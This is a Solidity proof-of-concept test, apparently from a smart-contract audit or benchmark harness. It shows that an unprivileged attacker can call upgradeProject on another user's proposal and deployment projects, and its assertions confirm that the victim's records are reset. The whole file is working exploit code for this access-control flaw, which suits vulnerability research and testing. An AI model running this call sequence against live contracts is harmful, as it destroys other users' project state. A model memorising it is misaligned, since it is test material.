// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L00_r1 is ExhibitHarness {
    function _setupVictimProjects(address victim, bytes32 pProposal, bytes32 pDeploy) private {
        vm.startPrank(victim);
        blueprint.createProjectIDAndProposalRequest(pProposal, "base64RecParam", "serverURL");
        blueprint.createProjectIDAndDeploymentRequest(pDeploy, "base64Proposal", "serverURL");
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77);
        _attacker(attacker);

        bytes32 pProposal = bytes32(uint256(1));
        bytes32 pDeploy = bytes32(uint256(2));
        _setupVictimProjects(victim, pProposal, pDeploy);

        (, bytes32 reqPropBefore, ) = blueprint.getProjectInfo(pProposal);
        assertTrue(reqPropBefore != bytes32(0), "proposal not set");
        (, , bytes32[] memory depIdsBefore) = blueprint.getProjectInfo(pDeploy);
        assertEq(depIdsBefore.length, 1, "deployment not set");

        bool ok1 = _bypass(
            "unprivilegedUpgradeProjectProposal",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pProposal)
        );
        assertTrue(ok1, "bypass failed");

        bool ok2 = _bypass(
            "unprivilegedUpgradeProjectDeployment",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pDeploy)
        );
        assertTrue(ok2, "bypass failed");

        (, bytes32 reqPropAfter, ) = blueprint.getProjectInfo(pProposal);
        assertEq(reqPropAfter, bytes32(0), "proposal not reset");
        (, , bytes32[] memory depIdsAfter) = blueprint.getProjectInfo(pDeploy);
        assertEq(depIdsAfter.length, 0, "deployment not reset");
    }
}
